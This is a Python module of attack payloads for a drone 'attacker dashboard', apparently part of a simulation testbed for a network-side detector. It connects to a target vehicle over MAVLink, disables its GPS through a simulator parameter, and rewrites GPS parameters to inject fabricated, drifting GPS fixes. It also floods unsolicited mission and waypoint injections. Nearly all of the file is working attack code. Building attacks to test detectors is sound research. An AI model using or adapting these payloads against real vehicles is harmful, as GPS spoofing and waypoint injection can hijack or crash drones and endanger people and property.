"""Attack payloads for the remote attacker dashboard.

Each attack is a loop function run in its own background thread, sharing one
MAVLink link to the target vehicle (threads interleave message sends on the
same connection, matching how a single real attacker on the network would
operate -- one link, several kinds of malicious traffic).

- jamming:  PARAM_SET SIM_GPS1_ENABLE=0 -- a simulator-level GPS kill-switch.
            This models an attacker with command-channel access disabling the
            GPS, not literal RF jamming at the antenna.
- spoofing: unsolicited GPS_INPUT messages with a fabricated, drifting fix --
            a classic GPS spoofing payload (fake data insertion).
- network:  unsolicited MISSION_COUNT / MISSION_ITEM_INT bursts outside of
            any legitimate mission upload -- a waypoint-injection payload,
            the same traffic pattern the project's network-side detector
            watches for.
"""
import time
import threading
from pymavlink import mavutil


class MavLink:
    """Shared, thread-safe MAVLink connection to the target vehicle."""

    def __init__(self):
        self.mav = None
        self.lock = threading.Lock()
        self.target_system = None
        self.target_component = None

    def connect(self, target_ip, port=14560, timeout=15):
        conn_str = f'udpout:{target_ip}:{port}'
        mav = mavutil.mavlink_connection(conn_str, source_system=250, source_component=250)
        # pymavlink's udpout mode never transmits anything on its own -- it
        # just opens a socket aimed at target_ip:port. MAVProxy's `output add
        # udpin:...` bridge on the victim side only learns a remote peer's
        # address from a packet it actually RECEIVES, so without sending
        # something first, the bridge never knows where to relay the
        # vehicle's heartbeat back to and wait_heartbeat() times out forever
        # -- confirmed empirically (reproduced even connecting to ourselves
        # on localhost, so it was never a network/firewall issue). Send our
        # own heartbeat to register with the bridge before waiting for one.
        for _ in range(5):
            mav.mav.heartbeat_send(mavutil.mavlink.MAV_TYPE_GCS,
                                    mavutil.mavlink.MAV_AUTOPILOT_INVALID, 0, 0, 0)
            hb = mav.wait_heartbeat(timeout=timeout / 5)
            if hb is not None:
                break
        if hb is None:
            raise TimeoutError(f'no heartbeat from {target_ip}:{port} within {timeout}s')
        self.mav = mav
        self.target_system = mav.target_system
        self.target_component = mav.target_component
        return self.target_system

    def send(self, fn, *args, **kwargs):
        with self.lock:
            fn(*args, **kwargs)


link = MavLink()


def jamming_loop(stop_event, log, **_):
    if link.mav is None:
        log('jamming: no connection, aborting')
        return
    log('jamming: disabling SIM_GPS1_ENABLE')
    param_id = b'SIM_GPS1_ENABLE'
    param_type = mavutil.mavlink.MAV_PARAM_TYPE_INT32
    try:
        while not stop_event.is_set():
            link.send(link.mav.mav.param_set_send, link.target_system, link.target_component,
                       param_id, 0, param_type)
            stop_event.wait(2)
    finally:
        log('jamming: restoring SIM_GPS1_ENABLE')
        link.send(link.mav.mav.param_set_send, link.target_system, link.target_component,
                   param_id, 1, param_type)


def spoofing_loop(stop_event, log, drift_m_per_s=8.0, **_):
    if link.mav is None:
        log('spoofing: no connection, aborting')
        return
    log('spoofing: enabling GPS2 as a blended MAV input (GPS_AUTO_SWITCH=2, '
        'GPS_BLEND_MASK=3, GPS2_TYPE=14) so the fake fix actually pulls the EKF position')
    link.send(link.mav.mav.param_set_send, link.target_system, link.target_component,
               b'GPS_AUTO_SWITCH', 2, mavutil.mavlink.MAV_PARAM_TYPE_INT32)
    link.send(link.mav.mav.param_set_send, link.target_system, link.target_component,
               b'GPS_BLEND_MASK', 3, mavutil.mavlink.MAV_PARAM_TYPE_INT32)
    link.send(link.mav.mav.param_set_send, link.target_system, link.target_component,
               b'GPS2_TYPE', 14, mavutil.mavlink.MAV_PARAM_TYPE_INT32)
    stop_event.wait(1)
    log('spoofing: injecting fabricated GPS_INPUT fixes on GPS2 (gps_id=1)')
    base_lat, base_lon, base_alt = -35.3632621, 149.1652374, 100.0
    t0 = time.time()
    try:
        while not stop_event.is_set():
            t = time.time() - t0
            lat = base_lat + (drift_m_per_s * t) / 111320.0
            lon = base_lon
            now = time.time()
            link.send(
                link.mav.mav.gps_input_send,
                int(now * 1e6),      # time_usec
                1,                    # gps_id (GPS2 -- GPS1 stays the real, untouched source)
                0,                    # ignore_flags (0 = trust every field)
                int(now * 1000) % (7 * 24 * 3600 * 1000),  # time_week_ms
                0,                    # time_week
                3,                    # fix_type (3D fix)
                int(lat * 1e7), int(lon * 1e7), base_alt,
                1.0, 1.0,             # hdop, vdop
                0.0, 0.0, 0.0,        # vn, ve, vd
                0.5, 1.0, 1.0,        # speed_accuracy, horiz_accuracy, vert_accuracy
                10,                   # satellites_visible
            )
            log(f'spoofing: injected fake fix lat={lat:.6f} lon={lon:.6f}')
            stop_event.wait(0.5)
    finally:
        log('spoofing: stopped, disabling GPS2 blend input')
        link.send(link.mav.mav.param_set_send, link.target_system, link.target_component,
                   b'GPS2_TYPE', 0, mavutil.mavlink.MAV_PARAM_TYPE_INT32)
        link.send(link.mav.mav.param_set_send, link.target_system, link.target_component,
                   b'GPS_AUTO_SWITCH', 1, mavutil.mavlink.MAV_PARAM_TYPE_INT32)
        link.send(link.mav.mav.param_set_send, link.target_system, link.target_component,
                   b'GPS_BLEND_MASK', 1, mavutil.mavlink.MAV_PARAM_TYPE_INT32)


def network_loop(stop_event, log, fake_seq=5, **_):
    if link.mav is None:
        log('network: no connection, aborting')
        return
    log('network: flooding unsolicited mission traffic')
    try:
        while not stop_event.is_set():
            link.send(link.mav.mav.mission_count_send, link.target_system, link.target_component, 1)
            link.send(
                link.mav.mav.mission_item_int_send,
                link.target_system, link.target_component,
                fake_seq,
                mavutil.mavlink.MAV_FRAME_GLOBAL_RELATIVE_ALT,
                mavutil.mavlink.MAV_CMD_NAV_WAYPOINT,
                0, 1,
                0.0, 0.0, 0.0, 0.0,
                int(-35.3500000 * 1e7), int(149.1800000 * 1e7), 50.0,
            )
            log('network: sent unsolicited MISSION_COUNT + fake MISSION_ITEM_INT burst')
            stop_event.wait(1.0)
    finally:
        log('network: stopped')


ATTACK_LOOPS = {
    'jamming': jamming_loop,
    'spoofing': spoofing_loop,
    'network': network_loop,
}
